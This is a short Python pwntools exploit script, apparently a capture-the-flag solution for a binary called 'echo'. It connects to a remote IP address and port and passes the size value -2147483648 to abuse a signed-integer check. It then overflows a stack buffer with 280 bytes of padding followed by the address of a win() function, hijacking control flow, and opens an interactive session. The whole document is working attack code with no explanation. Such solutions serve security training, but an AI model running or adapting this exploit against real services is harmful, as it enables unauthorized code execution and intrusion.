from pwn import *

elf = ELF('echo/echo')
p = remote('34.170.146.252', 63155)

win_addr = elf.symbols['win']
log.info(f"win() at {hex(win_addr)}")

p.sendlineafter(b'Size: ', b'-2147483648') 

payload = b'A' * 280 + p64(win_addr)
p.sendlineafter(b'Data: ', payload)

p.interactive()